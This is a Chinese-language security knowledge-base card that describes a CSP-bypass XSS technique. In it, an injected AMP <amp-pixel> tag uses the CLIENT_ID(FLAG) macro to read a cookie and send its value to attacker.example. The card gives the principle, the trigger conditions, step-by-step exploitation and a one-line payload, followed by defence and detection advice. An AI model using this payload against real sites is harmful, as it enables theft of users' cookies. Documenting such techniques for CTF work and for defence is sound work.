---
id: web-generic-xss-csp-amp-pixel-client-id-cookie-exfil
title: 页面加载 AMP 运行时时借 amp-pixel 组件：CLIENT_ID(FLAG) 宏替换读取同名 cookie 拼进请求 URL 外带
type: scenario
domain: web
path: web/generic/xss
technique: csp-amp-pixel-client-id-cookie-exfil
tags:
- xss
- csp
- csp-bypass
- amp
- amp-pixel
- client-id
- cookie-theft
- exfiltration
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T15:47:54+08:00'
  notes: 已对照原文核对：<amp-pixel src=...cid=CLIENT_ID(FLAG)> 取名为 FLAG 的 cookie 外带，payload 与原文一致；原文仅一行说明无截图，卡内已标 confidence low；无 CVE、无版本；dedup 无同 sink 卡。
url: /docs/web/generic/xss/web-generic-xss-csp-amp-pixel-client-id-cookie-exfil/
draft: false
kb_aliases:
- amp-pixel CLIENT_ID cookie 外带
- AMP cookie exfil
- CLIENT_ID(FLAG)
- amp library CSP bypass
---

## 一句话结论

当页面可加载 AMP 运行时（AMP 页面或其脚本在白名单/允许范围内）时，向页面注入 `<amp-pixel src="http://attacker.example/?cid=CLIENT_ID(FLAG)"></amp-pixel>`：AMP 组件在渲染时会把 URL 中的 `CLIENT_ID(FLAG)` 宏替换为名为 `FLAG` 的 cookie 值，并据替换后的 src 发起图片请求，从而在不直接执行任意 JS 的情况下把 cookie 外带到攻击者服务器。

## 原理

- **AMP 运行时是一套第三方脚本框架**：AMP 页面/组件依赖从 AMP 域加载的运行时脚本（常见于 CSP 白名单或 AMP 页面自身的宽松策略），其组件标签由运行时解析执行。
- **amp-pixel 是 AMP 内置的统计/打点组件**：`<amp-pixel src="...">` 在页面加载时会向 `src` 发起一个 GET 请求（像素打点），其 URL 支持 AMP 的替换宏（URL substitution）。
- **CLIENT_ID(name) 宏读 cookie**：AMP 的 `CLIENT_ID(scope)` 替换会把对应 scope（即名为 `name` 的 cookie）中的客户端标识值取出并写入 URL；因此 `CLIENT_ID(FLAG)` 会取 cookie 名为 `FLAG` 的值，在请求时拼进 `attacker.example/?cid=` 参数里，攻击者看访问日志即可拿到数据。
- **原文**：给出 `<amp-pixel src="http://your domain/?cid=CLIENT_ID(FLAG)"></amp-pixel>`，称其在某公开题中用于获取名字为 `FLAG` 的 cookie（原文未给出执行截图与 AMP 版本细节，属收录的 exp，confidence 记 low）。

## 触发条件

- 目标页面加载 AMP 运行时（AMP 页面，或 CSP/站点允许加载 `cdn.ampproject.org` 的 AMP 脚本）；
- 敏感数据在名为已知（如 `FLAG`）的非 HttpOnly cookie 中，可被 AMP JS 读取；
- 存在 HTML 注入点，可插入 `<amp-pixel>` 标签（或页面本身允许 AMP 组件）；
- 攻击者拥有可接收请求的域名/日志。

## 利用步骤

1. 确认页面加载 AMP 运行时、目标 cookie 名（如 `FLAG`）；
2. 在注入点放入 `<amp-pixel src="http://attacker.example/?cid=CLIENT_ID(FLAG)"></amp-pixel>`；
3. 浏览器加载 AMP 运行时并处理组件，`CLIENT_ID(FLAG)` 被替换为 cookie 值；
4. 在攻击者服务器日志中查看 GET 请求 `?cid=<FLAG 值>`，完成外带。

## PoC

```html
<amp-pixel src="http://attacker.example/?cid=CLIENT_ID(FLAG)"></amp-pixel>
```

## 变体与关联

- 变体：AMP 其它组件/宏（如 `amp-analytics`、`amp-list`、`QUERY_PARAM`、`CLIENT_ID(...)` 的其它 scope）也可把数据拼进请求；被读取的数据不限于 cookie，也可为 AMP 可访问的客户端标识/存储值。
- 关联：[[web-generic-xss-csp-allowlist-cdn-angularjs-template-injection]]、[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（同属"CSP 白名单域上的第三方前端库变成执行/外带原语"）、[[web-generic-xss-dns-prefetch-csp-cookie-dns-exfil]]（另一条无直接外带通道时的 cookie 带外方式）。
- 边界：cookie 为 HttpOnly 时 AMP 脚本读不到（`CLIENT_ID` 取不到值）；页面不是 AMP 且不加载 AMP 运行时；没有可插入组件标签的注入点；AMP 修复/收紧自定义组件与宏替换行为时失效。

## 检测与防御

- 防御：敏感 cookie 加 `HttpOnly`（从根上让 AMP/Javascript 读不到）；CSP 不放行 AMP 域（非 AMP 站点）；若必须用 AMP，审慎评估页面注入面。
- 检测：监控页面/请求中出现 `<amp-pixel`、`CLIENT_ID(` 等注入特征；审计访问日志中异常的 `amp-pixel` 外链（带 `cid=` 的第三方域请求）；检查 CSP 中是否放行 `cdn.ampproject.org` 并存在 HTML 注入点。
